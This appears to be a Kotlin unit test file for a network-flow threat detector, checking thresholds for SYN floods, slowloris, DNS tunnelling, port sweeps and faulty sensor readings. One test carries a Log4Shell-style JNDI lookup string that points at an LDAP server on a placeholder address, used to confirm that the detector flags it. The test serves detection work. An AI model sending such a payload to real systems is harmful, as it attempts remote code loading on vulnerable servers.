package com.saki.telemetry.engine

import com.saki.telemetry.core.InMemoryHmacSigner
import com.saki.telemetry.core.SakCryptoVault
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Before
import org.junit.Test
import kotlin.random.Random

class HeuristicFlowDetectorTest {

    private lateinit var vault: SakCryptoVault
    private lateinit var detector: HeuristicFlowDetector

    @Before
    fun setUp() {
        vault = SakCryptoVault(InMemoryHmacSigner())
        detector = HeuristicFlowDetector(vault)
    }

    @Test
    fun entropyEdgeCases_computeExpectedBounds() {
        assertEquals(0f, detector.computeShannonEntropy(ByteArray(0)), 0.0001f)
        assertEquals(0f, detector.computeShannonEntropy(ByteArray(256) { 0x41 }), 0.0001f)

        val twoSymbols = ByteArray(100) { i -> if (i % 2 == 0) 0 else 1 }
        assertEquals(1.0f, detector.computeShannonEntropy(twoSymbols), 0.001f)

        val uniform256 = ByteArray(256) { it.toByte() }
        assertEquals(8.0f, detector.computeShannonEntropy(uniform256), 0.001f)

        val oversized = ByteArray(HeuristicFlowDetector.MAX_ENTROPY_INSPECTION_BYTES + 10_000) { (it % 256).toByte() }
        assertEquals(8.0f, detector.computeShannonEntropy(oversized), 0.01f)
    }

    @Test
    fun baselineHttpsFlow_scoresBaselineAndHasValidHmac() {
        val payload = FlowTelemetryPayload(
            flowId = "TEST-BASE-1",
            sourceIp = "10.0.4.18",
            destinationIp = "10.0.1.44",
            destinationPort = 443,
            protocol = "TCP",
            payloadBytes = "GET /healthz HTTP/1.1\r\nHost: sim.local\r\n".toByteArray(),
            synPacketsPerSec = 4,
            distinctPortsTouched = 1
        )

        val verdict = detector.evaluateFlowSync(payload)

        assertEquals(ThreatTier.BASELINE, verdict.threatTier)
        assertTrue(verdict.severityScore < 2.0f)
        assertTrue(verdict.isSimulated)
        assertFalse(verdict.hikariPortBlocked)
        assertFalse(verdict.sensorFaultDetected)
        assertTrue(verdict.validationWarnings.isEmpty())
        assertTrue(
            vault.verifyEvidence(
                verdict.canonicalSigningMaterial(),
                verdict.evidenceSignature,
                verdict.signingKeyAlias
            )
        )
    }

    @Test
    fun synFloodThresholdBoundary_triggersAt800Only() {
        val below = detector.evaluateFlowSync(
            FlowTelemetryPayload(
                flowId = "SYN-799",
                sourceIp = "10.0.0.1",
                destinationIp = "10.0.0.2",
                destinationPort = 443,
                payloadBytes = "SYN".toByteArray(),
                synPacketsPerSec = 799
            )
        )
        val atThreshold = detector.evaluateFlowSync(
            FlowTelemetryPayload(
                flowId = "SYN-800",
                sourceIp = "10.0.0.1",
                destinationIp = "10.0.0.2",
                destinationPort = 443,
                payloadBytes = "SYN".toByteArray(),
                synPacketsPerSec = 800
            )
        )

        assertEquals(ThreatTier.BASELINE, below.threatTier)
        assertEquals(ThreatTier.CRITICAL, atThreshold.threatTier)
        assertEquals(8.8f, atThreshold.severityScore, 0.001f)
    }

    @Test
    fun slowlorisThreshold_requiresHighSocketsAndLowThroughput() {
        val fastEnough = detector.evaluateFlowSync(
            FlowTelemetryPayload(
                flowId = "SLOW-FALSE",
                sourceIp = "10.0.0.1",
                destinationIp = "10.0.0.2",
                destinationPort = 443,
                payloadBytes = "HTTP".toByteArray(),
                openSockets = 450,
                bytesPerSec = 64
            )
        )
        val slowloris = detector.evaluateFlowSync(
            FlowTelemetryPayload(
                flowId = "SLOW-TRUE",
                sourceIp = "10.0.0.1",
                destinationIp = "10.0.0.2",
                destinationPort = 443,
                payloadBytes = "HTTP".toByteArray(),
                openSockets = 400,
                bytesPerSec = 63
            )
        )

        assertEquals(ThreatTier.BASELINE, fastEnough.threatTier)
        assertEquals(ThreatTier.CRITICAL, slowloris.threatTier)
        assertEquals(8.4f, slowloris.severityScore, 0.001f)
    }

    @Test
    fun dnsTunneling_avoidsShortPayloadAndNonPort53FalsePositives() {
        val rng = Random(42)
        val highEntropyBytes = ByteArray(96) { rng.nextInt(33, 126).toByte() }

        val normalHttpsHighEntropy = detector.evaluateFlowSync(
            FlowTelemetryPayload(
                flowId = "HTTPS-HI-ENT",
                sourceIp = "10.0.0.1",
                destinationIp = "1.1.1.1",
                destinationPort = 443,
                protocol = "TCP",
                payloadBytes = highEntropyBytes
            )
        )
        val shortDnsPayload = detector.evaluateFlowSync(
            FlowTelemetryPayload(
                flowId = "DNS-SHORT",
                sourceIp = "10.0.0.1",
                destinationIp = "1.1.1.1",
                destinationPort = 53,
                protocol = "UDP",
                payloadBytes = "aB3\$xY9!kL2@".toByteArray() // < 32 bytes
            )
        )
        val dnsTunnel = detector.evaluateFlowSync(
            FlowTelemetryPayload(
                flowId = "DNS-TUNNEL",
                sourceIp = "10.0.0.1",
                destinationIp = "1.1.1.1",
                destinationPort = 53,
                protocol = "UDP",
                payloadBytes = highEntropyBytes
            )
        )

        assertEquals(ThreatTier.BASELINE, normalHttpsHighEntropy.threatTier)
        assertEquals(ThreatTier.BASELINE, shortDnsPayload.threatTier)
        assertEquals(ThreatTier.ELEVATED, dnsTunnel.threatTier)
        assertEquals(6.8f, dnsTunnel.severityScore, 0.001f)
    }

    @Test
    fun portSweepAndRestrictedPort_thresholdsAndCombinationWork() {
        val belowSweep = detector.evaluateFlowSync(
            FlowTelemetryPayload(
                flowId = "SWEEP-11",
                sourceIp = "10.0.0.1",
                destinationIp = "10.0.0.2",
                destinationPort = 8080,
                payloadBytes = "PROBE".toByteArray(),
                distinctPortsTouched = 11
            )
        )
        val sweepOnly = detector.evaluateFlowSync(
            FlowTelemetryPayload(
                flowId = "SWEEP-12",
                sourceIp = "10.0.0.1",
                destinationIp = "10.0.0.2",
                destinationPort = 8080,
                payloadBytes = "PROBE".toByteArray(),
                distinctPortsTouched = 12
            )
        )
        val restrictedAndSweep = detector.evaluateFlowSync(
            FlowTelemetryPayload(
                flowId = "SWEEP-HIKARI",
                sourceIp = "10.0.0.1",
                destinationIp = "10.0.0.2",
                destinationPort = 4444,
                payloadBytes = "PROBE".toByteArray(),
                distinctPortsTouched = 12
            )
        )

        assertEquals(ThreatTier.BASELINE, belowSweep.threatTier)
        assertEquals(ThreatTier.ELEVATED, sweepOnly.threatTier)
        assertEquals(6.2f, sweepOnly.severityScore, 0.001f)
        assertEquals(ThreatTier.ELEVATED, restrictedAndSweep.threatTier)
        assertEquals(7.4f, restrictedAndSweep.severityScore, 0.001f)
        assertTrue(restrictedAndSweep.hikariPortBlocked)
    }

    @Test
    fun deserializationMarker_isCaseInsensitive() {
        val verdict = detector.evaluateFlowSync(
            FlowTelemetryPayload(
                flowId = "GADGET-1",
                sourceIp = "10.0.0.1",
                destinationIp = "10.0.0.2",
                destinationPort = 8443,
                payloadBytes = "POST / \${JNDI:ldap://198.51.100.1/x}".toByteArray()
            )
        )
        assertEquals(ThreatTier.CRITICAL, verdict.threatTier)
        assertEquals(9.2f, verdict.severityScore, 0.001f)
    }

    @Test
    fun untrustedMalformedSensors_classifyAsSensorFaultWithWarnings() {
        val nanVerdict = detector.evaluateFlowSync(
            FlowTelemetryPayload(
                flowId = "SENSOR-NAN",
                sourceIp = "10.0.0.1",
                destinationIp = "10.0.0.2",
                destinationPort = 443,
                payloadBytes = "DATA".toByteArray(),
                emfSensorReading = Float.NaN
            )
        )
        val negTofVerdict = detector.evaluateFlowSync(
            FlowTelemetryPayload(
                flowId = "SENSOR-NEG-TOF",
                sourceIp = "10.0.0.1",
                destinationIp = "10.0.0.2",
                destinationPort = 443,
                payloadBytes = "DATA".toByteArray(),
                wifiTofMeters = -5.0f
            )
        )

        assertEquals(ThreatTier.SENSOR_FAULT, nanVerdict.threatTier)
        assertTrue(nanVerdict.sensorFaultDetected)
        assertTrue(nanVerdict.validationWarnings.isNotEmpty())

        assertEquals(ThreatTier.SENSOR_FAULT, negTofVerdict.threatTier)
        assertTrue(negTofVerdict.sensorFaultDetected)
    }

    @Test
    fun invalidAndOutOfBoundsInputs_areValidatedAndClampedSafely() {
        val nonUtf8Bytes = byteArrayOf(0xFF.toByte(), 0xFE.toByte(), 0x00, 0x80.toByte(), 0xC3.toByte())
        val verdict = detector.evaluateFlowSync(
            FlowTelemetryPayload(
                flowId = "   ",
                sourceIp = "999.999.999.999",
                destinationIp = "",
                destinationPort = 99_999,
                protocol = "BOGUS_PROTO",
                payloadBytes = nonUtf8Bytes,
                synPacketsPerSec = -10,
                distinctPortsTouched = -5,
                openSockets = -1,
                bytesPerSec = -100
            )
        )

        assertEquals("UNSPECIFIED-FLOW", verdict.flowId)
        assertEquals("0.0.0.0", verdict.destinationIp)
        assertEquals(65_535, verdict.destinationPort)
        assertEquals("OTHER", verdict.protocol)
        assertEquals(ThreatTier.BASELINE, verdict.threatTier)
        assertTrue(verdict.validationWarnings.size >= 7)
    }
}
